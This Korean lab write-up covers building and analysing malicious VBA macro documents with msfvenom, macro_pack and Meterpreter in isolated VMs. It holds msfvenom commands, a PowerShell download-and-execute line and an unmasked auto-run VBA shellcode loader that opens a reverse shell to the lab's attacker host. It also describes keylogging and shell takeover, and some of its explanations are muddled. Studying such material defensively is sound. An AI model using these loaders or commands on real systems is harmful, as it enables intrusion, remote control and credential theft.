---
layout: post
title: "VBA 매크로 기반 악성 문서 분석 실습"
date: 2026-12-17
categories: ["cyber-security", "OS", "Network"]
notion_source: "https://app.notion.com/p/VBA-439aa16a5aa481c78fb9f33028faff08"
---

VBA 매크로가 포함된 Office 문서의 실행 흐름을 실습 환경에서 관찰하고, 매크로 기반 초기 실행, 외부 파일 접근, 후속 페이로드 전달 시도 및 시스템 행위를 분석한다. 본 문서는 **방어·분석 교육용 실습 기록**이며, 실제 악성코드 배포나 외부 시스템 접근을 목적으로 하지 않는다.

> \[!WARNING\] 실습 안전 범위  
Windows 분석 VM과 Kali 실습 VM을 격리된 Host-only/Internal 네트워크에서만 사용한다. 실제 악성 다운로더·백도어의 외부 통신, 지속성 확보, 원격 제어 기능을 구현하거나 운영하지 않는다. 해당 단계는 무해한 로컬 테스트 파일 또는 네트워크 시뮬레이터로 대체하고, 행위 관찰과 탐지 포인트를 기록한다.

## 1. 실습 개요

| 항목 | 내용 |
| --- | --- |
| 주제 | VBA 매크로 기반 악성 문서의 구조와 행위 분석 |
| 문서 형식 | `.docm` |
| 분석 관점 | 정적 분석, 매크로 코드 검토, 동적 행위 관찰, 흔적 수집 |
| Kali 도구 | msfvenom, macro\_pack (버전 및 사용 옵션은 실습 당시 기록) |
| Windows 도구 | Microsoft Word, mspaint.exe, Process Monitor, Process Explorer, Windows Defender 또는 실습용 모니터링 도구 |
| 네트워크 | 격리된 가상 네트워크 / 외부 통신 차단 |
| 결과물 | 실습용 문서, VBA 코드 스냅샷, 프로세스·파일·네트워크 관찰 결과 |

### 1.1 실습 환경

- Kali Linux: \[2018\]
- Windows 분석 VM: \[xp(192.168.2.182), windows 7(192.168.2.181)\]
- Office 버전: \[2007\]
- 가상화 환경: \[VMware\]
- 네트워크 모드: \[Internal\]

[분석 이미지 1 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#94bc6690280841cfb622eb3cfe340e8b)

**화면 설명 — Windows 7 분석 VM**

Windows 7 가상 머신의 화면을 실습 대상 환경으로 기록한다. 뒤의 매크로 문서 실행 및 프로세스 관찰 결과는 이 VM에서 수집한 자료인지 구분해 기록한다. 화면에 보이는 IP 주소와 실제 연결 정보가 일치하는지도 함께 확인한다.

**\[Windows 7\]                                                                                                                                **

[분석 이미지 2 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#0bea7107d77e45558a12dfda60ddd5c6)

**화면 설명 — Windows XP 실습 VM**

Windows XP 환경을 별도 대상 VM으로 준비한 화면이다. Windows 7과 XP는 운영체제 및 Office 호환성이 다르므로, 동일한 문서라도 실행 결과가 달라질 수 있다. 분석 결과에는 실제 실행한 VM을 명시한다.

**\[Windows xp\]**

[분석 이미지 3 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#fa6b9a55ae534084aeba2677ad2ad878)

**화면 설명 — Kali Linux 실습 VM**

Kali Linux를 도구 실행 및 실습 관찰용 시스템으로 사용한 구성이다. Windows 분석 VM과 동일한 Internal 네트워크에 연결되어 있는지 확인하고, 외부 네트워크로 라우팅되지 않도록 격리 상태를 유지한다.

## 2. 전체 실습 흐름

1. 테스트용 VBA 매크로를 활용한 악성 스크립트 제작
2. msfvenom을 이용한 payload 생성
3. VBA 매크로 삽입 위치와 자동 실행 결과 확인
4. 매크로 실행 시 mspaint.exe 프로세스 생성 여부 관찰 및 kali에서 reverse\_tcp로 윈도우 조작
5. 다운로더 유형 문서의 행위 흐름을 로컬 시뮬레이션으로 재현
6. macro\_pack으로 생성된 문서의 구조와 매크로 내용 검토
7. `vba-3.docm` 실행 전 정적 검사 및 격리 VM에서의 행위 관찰
8. 백도어 유형 문서에서 나타날 수 있는 행위와 탐지 지표 분석
9. 실습 결과 및 방어 관점 정리

## 3. msfvenom으로 악성 문서 파일 제작

kali에서 msfvenom을 활용하여 mspaint.exe가 실행되는 vba 스크립트를 제작한다.

msfvenom -a x86 --platform windows -p windows/exec -f vba cmd='mspaint.exe

[분석 이미지 4 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#71100f9a755949afbec741520d401d88)

**화면 설명 — msfvenom VBA 출력 확인**

터미널에 표시된 출력은 VBA 형식 산출물의 크기와 코드 구조를 확인하기 위한 증거다. 출력에 `CreateThread`, `VirtualAlloc`, `RtlMoveMemory`가 포함되어 있다면 단순히 그림판을 여는 매크로가 아니라 메모리에 데이터를 적재해 실행하는 방식임을 의미한다. 따라서 이를 일반적인 VBA 자동화 코드와 구분해 고위험 행위이다.

[분석 이미지 5 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#8f3a284331fb4e9484114e39f79caf27)

**\[SCREENSHOT-02\] msfvenom **

```c++
No encoder or badchars specified, outputting raw payload
Payload size: 196 bytes
Final size of vba file: 2184 bytes
#If Vba7 Then
	Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal Cgyubh As Long, ByVal Xsiftwgk As Long, ByVal Iulevvzl As LongPtr, Vhw As Long, ByVal Niv As Long, Veh As Long) As LongPtr
	Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal Pdiui As Long, ByVal Qkqcl As Long, ByVal Bacddolm As Long, ByVal Tkreoun As Long) As LongPtr
	Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal Gbbfwmb As LongPtr, ByRef Ffpsot As Any, ByVal Hry As Long) As LongPtr
#Else
	Private Declare Function CreateThread Lib "kernel32" (ByVal Cgyubh As Long, ByVal Xsiftwgk As Long, ByVal Iulevvzl As Long, Vhw As Long, ByVal Niv As Long, Veh As Long) As Long
	Private Declare Function VirtualAlloc Lib "kernel32" (ByVal Pdiui As Long, ByVal Qkqcl As Long, ByVal Bacddolm As Long, ByVal Tkreoun As Long) As Long
	Private Declare Function RtlMoveMemory Lib "kernel32" (ByVal Gbbfwmb As Long, ByRef Ffpsot As Any, ByVal Hry As Long) As Long
#EndIf

Sub Auto_Open()
	Dim Jhkhf As Long, Fwczslr As Variant, Qxhvur As Long
#If Vba7 Then
	Dim  Xorgxzvpl As LongPtr, Izvt As LongPtr
#Else
	Dim  Xorgxzvpl As Long, Izvt As Long
#EndIf
	Fwczslr = Array("[MASKED: payload byte sequence]")

	Xorgxzvpl = VirtualAlloc(0, UBound(Fwczslr), &H1000, &H40)
	For Qxhvur = LBound(Fwczslr) To UBound(Fwczslr)
		Jhkhf = Fwczslr(Qxhvur)
		Izvt = RtlMoveMemory(Xorgxzvpl + Qxhvur, Jhkhf, 1)
	Next Qxhvur
	Izvt = CreateThread(0, 0, Xorgxzvpl, 0, 0, 0)
End Sub
Sub AutoOpen()
	Auto_Open
End Sub
Sub Workbook_Open()
	Auto_Open
End Sub

```

Array안의 내용은 그림판의 cmd를 활용하여 그림판을 실행하는 명령이며 vba에 의해 실행된다. 사용자가 워드파일을 열면 vba가 실행되고, mspaint.exe가 실행되며, 여기서 공격자의 kali로 reverse\_tcp를 시도하여 연결을 맺은 후 공격자는 사용자의 컴퓨터에 접속하게 되는 실습이다. if vba7 부터 end sub까지 복사해서 notepa++에 복사 붙여넣기 한다.

엑셀을 실행하여 vba 스크립트를 매크로에 삽입한다

[분석 이미지 6 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#a9531716019d46abbd1d84dba31cfd50)

**화면 설명 — VBA 편집기 진입 및 모듈 확인**

[분석 이미지 7 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#510d9673dee84733b5acc325f70c263e)

**화면 설명 — VBA 코드가 삽입된 상태**

파일 형식을 .xlsm으로 변경

[분석 이미지 8 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#0f7d126e494943bba04f834a47ec3c23)

**화면 설명 — 매크로 포함 형식으로 저장**

매크로를 보존할 수 있는 Office 파일 형식으로 저장하는 단계다. 일반 문서 형식과 달리 매크로 프로젝트가 파일 안에 유지될 수 있으므로, 파일 확장자뿐 아니라 실제 컨테이너 내부에 VBA 프로젝트가 포함되었는지 확인

[분석 이미지 9 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#abaf460c0d6e458485b67c2f14aaffc3)

**화면 설명 — 저장된 매크로 문서 확인**

[분석 이미지 10 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#ec6b693f9aa742d5936f9a5bb8e06ee3)

**화면 설명 — 문서 열기 및 매크로 보안 상태**

그림판이 실행된것을 확인

[분석 이미지 11 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#99d5a2e9765043d38c13c5ce7fb12d16)

**화면 설명 — mspaint.exe 실행 결과**

vba를 활용한 Downloader 악성 파일 제작.

```c++
msfvenom -a x86 --platform windows -p windows/exec -f vba \
cmd="PowerShell (New-Object System.Net.WebClient).
DownloadFile('http://[MASKED_HOST]/[MASKED_FILE]', \
'[MASKED_LOCAL_PATH]');(New-Object -com Shell.Application).ShellExecute('[MASKED_LOCAL_PATH]');"
```

[분석 이미지 12 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#be85cf3a60fe4b3891b247d2fa0bd45e)

**화면 설명 — 다운로더 유형 코드의 정적 분석**

```c++
#If Vba7 Then
	Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal Ngsttju As Long, ByVal Zui As Long, ByVal Xfwpay As LongPtr, Dzffrp As Long, ByVal Qdfbeum As Long, Zxm As Long) As LongPtr
	Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal Xrnxip As Long, ByVal Ojfjtn As Long, ByVal Glvx As Long, ByVal Jlqy As Long) As LongPtr
	Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal Sxv As LongPtr, ByRef Ktjp As Any, ByVal Uqxmxm As Long) As LongPtr
#Else
	Private Declare Function CreateThread Lib "kernel32" (ByVal Ngsttju As Long, ByVal Zui As Long, ByVal Xfwpay As Long, Dzffrp As Long, ByVal Qdfbeum As Long, Zxm As Long) As Long
	Private Declare Function VirtualAlloc Lib "kernel32" (ByVal Xrnxip As Long, ByVal Ojfjtn As Long, ByVal Glvx As Long, ByVal Jlqy As Long) As Long
	Private Declare Function RtlMoveMemory Lib "kernel32" (ByVal Sxv As Long, ByRef Ktjp As Any, ByVal Uqxmxm As Long) As Long
#EndIf

Sub Auto_Open()
	Dim Cjhsxlcu As Long, Mtfsd As Variant, Wnxakvhls As Long
#If Vba7 Then
	Dim  Guvgixfj As LongPtr, Ygenaghb As LongPtr
#Else
	Dim  Guvgixfj As Long, Ygenaghb As Long
#EndIf
	Mtfsd = Array("[MASKED: payload byte sequence]")

	Guvgixfj = VirtualAlloc(0, UBound(Mtfsd), &H1000, &H40)
	For Wnxakvhls = LBound(Mtfsd) To UBound(Mtfsd)
		Cjhsxlcu = Mtfsd(Wnxakvhls)
		Ygenaghb = RtlMoveMemory(Guvgixfj + Wnxakvhls, Cjhsxlcu, 1)
	Next Wnxakvhls
	Ygenaghb = CreateThread(0, 0, Guvgixfj, 0, 0, 0)
End Sub

```

[분석 이미지 13 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#4a0552b730f94fa9993524d5c2374261)

**화면 설명 — 다운로더 문서 구성 단계**

다운로더 유형 VBA가 문서 프로젝트에 포함되는 과정을 기록한 화면

[분석 이미지 14 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#74a35a5dcff94a9dacc5061880699229)

**화면 설명 — 생성된 문서 또는 매크로 결과 확인**

[분석 이미지 15 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#45dead8b28f64eee98541727ce80c6e6)

**화면 설명 — 문서 및 VBA 구성 확인**

문서가 생성된 뒤 내부 매크로 구성을 확인하는 과정

[분석 이미지 16 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#6c43c21a4cb844ddb6ce14a61cceb89a)

**화면 설명 — 다운로더 관련 실행 흔적 확인**

다운로더 실습 과정에서 생성된 결과를 확인

### macro-pack을 활용한 악성 문서 파일 제작

```c++
macro_pack -f VBA-3.vba -o -G Vba-3.docm
```

[분석 이미지 17 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#8688c2dd4f7c4d51a60c1f4867e43127)

**화면 설명 — macro\_pack 실행 결과**

터미널에서 macro\_pack을 실행해 Office 문서 산출물을 다루는 단계

[분석 이미지 18 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#242d20fc9767407a900444d7efcc4eee)

**화면 설명 — macro\_pack 산출물 확인**

생성된 문서가 지정한 경로에 존재하는지 확인하는 화면으로 사용

Vba-3.docm 악성 문서 파일 실행

[분석 이미지 19 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#3e7ce1e3c05e4ca1964bc5975f79b798)

**화면 설명 — Vba-3.docm 문서 열기**

분석 대상 문서를 Windows VM에서 여는 단계

그림판이 실행되었는지 확인 후 종료

[분석 이미지 20 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#e405aec1563c49fc9ea6edb726796c4e)

**화면 설명 — 그림판 실행 여부 확인**

문서 실행 뒤 그림판 창이 표시되는지 확인한 화면

```c++
macro_pack -f VBA-4.vba -o -G Vba-4.docm
```

[분석 이미지 21 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#a0ff56ee24484001985eea3981f0f325)

**화면 설명 — 두 번째 macro\_pack 문서 생성 단계**

별도 VBA 입력 파일을 사용해 추가 문서 산출물을 만드는 단계다.

[분석 이미지 22 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#f0bfcde8f32e448096a8d889bbf4da7b)

생성된 문서가 정상적으로 저장되었는지 확인

[분석 이미지 23 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#19ccb2972a1e4e6a820ee220bade2999)

**화면 설명 — PowerShell 관련 행위 관찰**

이 단계는 문서 실행 후 PowerShell이 관여하는 다운로더 유형 행위를 분석하는 구간이다. 방어 관점에서는 Office 프로세스가 PowerShell을 자식 프로세스로 생성했는지, 명령행에 원격 URL이나 파일 경로가 포함되었는지, 보안 로그에 관련 이벤트가 남았는지를 확인한다. 실제 파일 다운로드·실행 성공 여부는 별도 증거로 검증한다.

powershell을 이용하여 악성코드를 다운로드 하고 실행확인

[이미지 블록은 원본 Notion 페이지에서 확인](https://app.notion.com/p/VBA-439aa16a5aa481c78fb9f33028faff08)

**화면 설명 — 다운로드 이후 파일 및 실행 흔적 확인**

PowerShell 관련 실습에서 생성되었다고 기록한 파일의 존재 여부를 확인하는 자료다. 파일이 생성되었는지, 경로와 해시가 무엇인지, 실제 실행 이벤트가 있었는지를 구분해 기록한다. 화면만으로 악성코드 실행 성공을 단정하지 않는다.

<p>
kali에서 meterpreter를 활용하여 reverse\_tcp 동작을 수행하는 코드 제작 
</p>

[분석 이미지 24 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#a5b1a03b417c4d1bbd421e5d0fee2e65)

**화면 설명 — 원격 연결 유형의 코드 정적 분석**

이 구간은 VBA 내부에 네트워크 연결 동작과 관련된 데이터가 포함된 샘플을 분석하는 단계다. 코드에서 확인한 IP 주소와 포트는 IOC 후보로 기록하되, 실제 연결 여부는 핸들러 로그와 네트워크 캡처로 교차 검증한다. 실행 가능한 원격 제어 코드는 문서에 다시 복사하거나 재사용하지 않는다.

[분석 이미지 25 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#e0a3b512edb741ee91be7da6a2e8fe6d)

**화면 설명 — 연결 대기 측 구성 확인**

Kali 측 실습 도구가 연결 이벤트를 관찰하도록 준비된 화면.

```c++
#If Vba7 Then
	Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal Asfquf As Long, ByVal Zso As Long, ByVal Jxa As LongPtr, Ugibkrp As Long, ByVal Xzx As Long, Cysqfhlvl As Long) As LongPtr
	Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal Nmiwrwy As Long, ByVal Cud As Long, ByVal Pohxjlbli As Long, ByVal Dlgjc As Long) As LongPtr
	Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal Oxonjtnz As LongPtr, ByRef Bexu As Any, ByVal Juvw As Long) As LongPtr
#Else
	Private Declare Function CreateThread Lib "kernel32" (ByVal Asfquf As Long, ByVal Zso As Long, ByVal Jxa As Long, Ugibkrp As Long, ByVal Xzx As Long, Cysqfhlvl As Long) As Long
	Private Declare Function VirtualAlloc Lib "kernel32" (ByVal Nmiwrwy As Long, ByVal Cud As Long, ByVal Pohxjlbli As Long, ByVal Dlgjc As Long) As Long
	Private Declare Function RtlMoveMemory Lib "kernel32" (ByVal Oxonjtnz As Long, ByRef Bexu As Any, ByVal Juvw As Long) As Long
#EndIf

Sub Auto_Open()
	Dim Ftsl As Long, Egf As Variant, Xxgxlrawu As Long
#If Vba7 Then
	Dim  Vfkq As LongPtr, Dnj As LongPtr
#Else
	Dim  Vfkq As Long, Dnj As Long
#EndIf
	Egf = Array(232,130,0,0,0,96,137,229,49,192,100,139,80,48,139,82,12,139,82,20,139,114,40,15,183,74,38,49,255,172,60,97,124,2,44,32,193,207,13,1,199,226,242,82,87,139,82,16,139,74,60,139,76,17,120,227,72,1,209,81,139,89,32,1,211,139,73,24,227,58,73,139,52,139,1,214,49,255,172,193, _
207,13,1,199,56,224,117,246,3,125,248,59,125,36,117,228,88,139,88,36,1,211,102,139,12,75,139,88,28,1,211,139,4,139,1,208,137,68,36,36,91,91,97,89,90,81,255,224,95,95,90,139,18,235,141,93,104,51,50,0,0,104,119,115,50,95,84,104,76,119,38,7,255,213,184,144,1,0,0,41, _
196,84,80,104,41,128,107,0,255,213,106,10,104,192,168,2,50,104,2,0,17,92,137,230,80,80,80,80,64,80,64,80,104,234,15,223,224,255,213,151,106,16,86,87,104,153,165,116,97,255,213,133,192,116,12,255,78,8,117,236,104,240,181,162,86,255,213,106,0,106,4,86,87,104,2,217,200,95,255,213, _
139,54,106,64,104,0,16,0,0,86,106,0,104,88,164,83,229,255,213,147,83,106,0,86,83,87,104,2,217,200,95,255,213,1,195,41,198,117,238,195)

	Vfkq = VirtualAlloc(0, UBound(Egf), &H1000, &H40)
	For Xxgxlrawu = LBound(Egf) To UBound(Egf)
		Ftsl = Egf(Xxgxlrawu)
		Dnj = RtlMoveMemory(Vfkq + Xxgxlrawu, Ftsl, 1)
	Next Xxgxlrawu
	Dnj = CreateThread(0, 0, Vfkq, 0, 0, 0)
End Sub
Sub AutoOpen()
	Auto_Open
End Sub
Sub Workbook_Open()
	Auto_Open
End Sub

```

reverse\_tcp 대기 설정

[분석 이미지 26 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#389a8371be9c4d789b335789a8b03a0d)

**화면 설명 — Kali 측 연결 대기 상태**

연결을 수신하기 위한 실습 환경의 상태를 기록한다. 대기 중인 포트와 네트워크 인터페이스가 격리된 실습망에 한정되어 있는지 확인하고, 외부에서 접근 가능한 주소로 노출되지 않도록 한다.

[분석 이미지 27 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#aff246ce35f54f00acb46bc1db7b2784)

**화면 설명 — 연결 이벤트 또는 세션 상태 확인**

화면에 연결 이벤트가 표시된다면 원격 시스템과 실습 호스트 사이에 통신이 발생했다는 정황으로 기록한다. 연결 방향, 양 끝점 IP·포트, 세션 유형 및 발생 시각을 남긴다. 연결 성공과 세션 내부 명령 실행 성공은 서로 다른 단계다.

[분석 이미지 28 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#5f48ae325b914a25980c94845686a94e)

**화면 설명 — 세션 또는 연결 로그 추가 확인**

앞선 연결 이벤트와 비교해 세션 식별자, 연결 상태, 원격 주소가 일치하는지 확인한다. 세션 목록에 항목이 표시되는 것은 세션이 등록되었다는 의미이며, 대상 시스템의 상세 정보가 수집되었다는 뜻은 아니다.

[분석 이미지 29 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#3a383a94607b4e8ab1428d43753b81b8)

**화면 설명 — 문서 실행 전후 대상 VM 상태**

대상 VM에서 문서 실행이 이루어진 시점과 화면 변화를 기록한다. 사용자 화면 변화는 보조 증거로 취급하고, 프로세스 생성 로그 및 시스템 이벤트와 시간대를 맞춰 실제 행위를 검증한다.

test-vba.docm 악성 파일 실행

[분석 이미지 30 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#317c29d7f53f4bfab4fd8a074034c4f5)

**화면 설명 — test-vba.docm 실행 단계**

<p>
분석용 문서를 대상 VM에서 연 시점의 화면이다. 문서 열기 시각, 매크로 경고 여부, 사용자가 수행한 동작을 기록한다. 
</p>

kali에서 reverse\_tcp가 수행되어 연결이 맺어진것을 확인

[분석 이미지 31 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#7cec843df71948a39e0ddfac9683b6a9)

**화면 설명 — 세션 목록과 연결 정보**

### 세션 목록 확인과 Meterpreter 프롬프트 구분

첨부 화면에서는 `sessions -i` 명령으로 활성 세션 목록을 조회한 결과가 표시된다. 목록에는 Session ID `2`, 유형 `meterpreter x86/windows`, 계정 정보 `MSDN-SPECIAL\\Administrator`, 연결 정보 `192.168.2.50:4444 -> 192.168.2.181:49194`가 나타난다. 따라서 이 화면은 **Meterpreter 세션이 생성되어 목록에 등록된 상태**를 보여준다.

다만 화면 하단의 프롬프트는 계속 `msf exploit(multi/handler) >`로 표시되어 있다. 이어서 입력한 `sysinfo`는 Meterpreter 내부 명령이 아니라 Metasploit 콘솔에 입력된 것이므로 `Unknown command: sysinfo`가 출력된 것이다. 이 화면만으로는 Meterpreter 상호작용 프롬프트에 진입했거나 원격 시스템 정보를 조회했다고 판단할 수 없다.

| 화면에서 확인되는 항목 | 해석 |
| --- | --- |
| `Active sessions`에 ID 2 표시 | 세션이 등록되어 있음 |
| `meterpreter x86/windows` | 세션 유형과 아키텍처 정보 |
| `192.168.2.50:4444 -> 192.168.2.181:49194` | 화면에 표시된 연결 양 끝점 |
| `msf exploit(multi/handler) >` | 현재 입력 위치는 msfconsole |
| `Unknown command: sysinfo` | 현재 콘솔에서 해당 명령을 인식하지 못함 |

**분석 기록:** 세션 생성은 확인되지만, 첨부 화면에서는 Meterpreter 내부 명령 실행 결과가 확인되지 않는다. 따라서 `sysinfo` 결과, 대상 OS 세부 정보, 프로세스 정보 등은 이 스크린샷의 증거로 기재하지 않는다.

**\[SCREENSHOT\] 세션 목록과 잘못된 명령 입력 위치 확인**

참고: [Metasploit 공식 문서 - Managing Sessions](https://docs.metasploit.com/docs/using-metasploit/basics/managing-sessions.html), [Rapid7 - Manage Meterpreter and Shell Sessions](https://docs.rapid7.com/metasploit/manage-meterpreter-and-shell-sessions/)

[분석 이미지 32 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#21a00abcc271424aafea206ee1aa4c4a)

**화면 설명 — 세션 목록과 명령 프롬프트 상태**

첨부된 세션 목록에서 세션 ID와 유형이 확인되는지 살펴본다. 프롬프트가 Metasploit 콘솔인지 Meterpreter 내부인지 구분하고, `Unknown command`가 표시되면 해당 명령이 실행된 환경을 잘못 선택했을 가능성을 분석 메모에 남긴다. 이 화면에서는 연결 등록 여부와 명령 실행 여부를 별도로 판정한다.

<p>
ipconfig 
</p>

[분석 이미지 33 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#9e11eec875d04d108dfbcec6bb257645)

**화면 설명 — 네트워크 구성 정보 확인 기록**

대상 시스템의 네트워크 인터페이스와 IP 구성 정보를 확인한 결과를 정리하는 화면이다. 실습 환경 표에 기재한 주소와 비교해 대상 VM의 실제 주소가 일치하는지 검증한다. 주소는 내부 실습망 정보로만 취급하고 외부 공개 시 마스킹한다.

ps 로 프로세스 확인

[분석 이미지 34 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#faf423c99ab44a23bdd7b5fd0f4b4096)

**화면 설명 — 프로세스 목록 관찰**

대상 시스템에서 실행 중인 프로세스 목록을 확인한 화면으로 기록한다. 분석 시 프로세스 이름뿐 아니라 PID, 실행 경로, 계정, 부모 프로세스와 시작 시각을 함께 수집한다. 의심 프로세스는 정상 Windows 프로세스와 이름이 비슷할 수 있으므로 경로와 서명도 확인한다.

타겟시스템 screenshot. root 하위에 tqMscmra.jpeg로 저장

[분석 이미지 35 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#4c3323a9d2e4429c9da031276345f9d2)

**화면 설명 — 대상 VM의 화면 캡처 파일 확인**

대상 시스템에서 화면 캡처 파일이 생성된 정황을 기록한 부분이다. 파일명과 저장 위치는 증거로 남기되, 캡처 이미지에 계정 정보나 개인정보가 포함되어 있으면 포트폴리오 공개본에서는 반드시 가린다. 파일 생성 사실과 실제 화면 수집 범위는 구분해 설명한다.

[분석 이미지 36 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#59f05a46f8b8483aac8d0e5647716e64)

**화면 설명 — 캡처 파일의 생성 위치 또는 결과 확인**

앞선 화면 캡처 행위와 연결되는 파일 또는 저장 위치를 확인하는 자료다. 파일 생성 시각, 크기, 해시를 기록하면 다른 이벤트와의 시간 상관분석에 활용할 수 있다.

타겟 시스템 키보드 스니핑

[분석 이미지 37 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#91383589103f477a88df001b6784f16f)

**화면 설명 — 키보드 입력 수집 기능 관련 화면**

키보드 입력 수집은 사용자 입력 정보 노출로 이어질 수 있는 고위험 행위다. 이 자료는 기능 구현이나 재현 절차가 아니라, 키 입력 수집 기능이 악용될 수 있다는 사실과 탐지·대응 관점을 설명하는 증거로만 사용한다. 실제 입력 내용이나 계정·비밀번호가 보이면 문서 공개 전에 삭제 또는 마스킹한다.

window7 에서 메모장 open 후 키보드 타이핑

[분석 이미지 38 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#d84d81b6f9d4428aace9e5448f57f120)

**화면 설명 — Windows 7 메모장 입력 테스트**

메모장에 테스트 문자열을 입력해 키 입력 이벤트가 관찰되는지 확인한 장면으로 설명한다. 포트폴리오에는 실제 키 입력값을 싣지 않고 테스트 수행 여부와 관찰된 이벤트만 기록한다. 이 테스트는 실습 VM의 가상 입력에 한정하고 실제 사용자 데이터를 수집하지 않는다.

[분석 이미지 39 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#defbd4cfea784f1fad6e3be3e717ad6d)

**화면 설명 — 키 입력 관찰 결과**

앞선 테스트 입력과 연관된 관찰 결과를 정리하는 화면이다. 결과를 공유할 때는 입력 내용이 아니라 이벤트 발생 여부, 수집 시각, 관련 프로세스만 남긴다. 사용자 입력을 수집하거나 외부로 전송하는 동작은 재현하지 않는다.

타겟 시스템 shell 장악

[분석 이미지 40 — Notion 원본에서 확인](https://app.notion.com/p/439aa16a5aa481c78fb9f33028faff08#97d988bbe6f54abc87704f2fe4852126)

**화면 설명 — 원격 명령 실행 흔적에 대한 분석**

이 화면은 원격 세션을 통해 대상 시스템의 명령 실행이 이루어졌다고 기록한 구간이다. 침해사고 분석에서는 명령 자체를 재현하기보다 실행 계정, 프로세스 계보, 명령행 기록, 관련 이벤트 로그를 통해 행위 범위를 검증한다. 공개용 문서에서는 원격 제어 기능의 사용법이나 민감한 출력값을 제거한다.

### 

## 4. VBA 매크로 삽입 및 자동 실행 구조

### 4.1 문서 구조

- 파일명: \[파일명\]
- 확장자: `.docm`
- VBA 프로젝트 포함 여부: \[확인 결과\]
- 매크로 모듈 및 이벤트: \[모듈명 / 이벤트명\]
- 문서 열기 시점과 매크로 호출 흐름: \[관찰 결과\]

### 4.2 코드 검토 포인트

- `AutoOpen`, `Document_Open` 등 자동 실행 이벤트 사용 여부
- 외부 명령 또는 프로세스 실행 관련 호출 여부
- 문자열 난독화 및 분할 여부
- 파일·레지스트리·네트워크 관련 API 사용 여부
- 오류 처리 및 실행 조건

**\[SCREENSHOT-05\] Word 문서의 매크로 편집기 및 모듈 목록**

**\[SCREENSHOT-06\] VBA 코드 주요 구간**

**\[SCREENSHOT-07\] 매크로 실행 전 보안 경고 / Trust Center 설정**

> 코드 원문을 첨부할 경우, 실행 가능한 페이로드나 외부 통신·지속성 코드는 제거하고 핵심 행위가 드러나는 비실행 발췌본을 사용한다.

## 5. VBA 기반 다운로더 문서 행위 분석

### 5.1 분석 목적

매크로 문서가 외부 리소스를 참조하고 후속 파일을 확보하려는 전형적인 흐름을 이해한다. 실제 외부 서버에서 실행 파일을 내려받거나 실행하지 않고, 로컬 웹 서버 또는 모의 응답으로 다운로드 시도와 파일 생성 이벤트만 재현한다.

### 5.2 분석 흐름

1. 문서 열기 및 매크로 실행 조건 확인
2. VBA에서 URL·도메인·경로 문자열 참조 여부 확인
3. 네트워크 연결 시도 이벤트 관찰
4. 파일 생성 경로와 파일명 확인
5. 후속 파일 실행 여부 확인 (실습에서는 실행 차단)
6. 생성 파일 해시 및 파일 유형 확인

**\[SCREENSHOT-08\] VBA 내 URL 또는 네트워크 관련 문자열 확인**

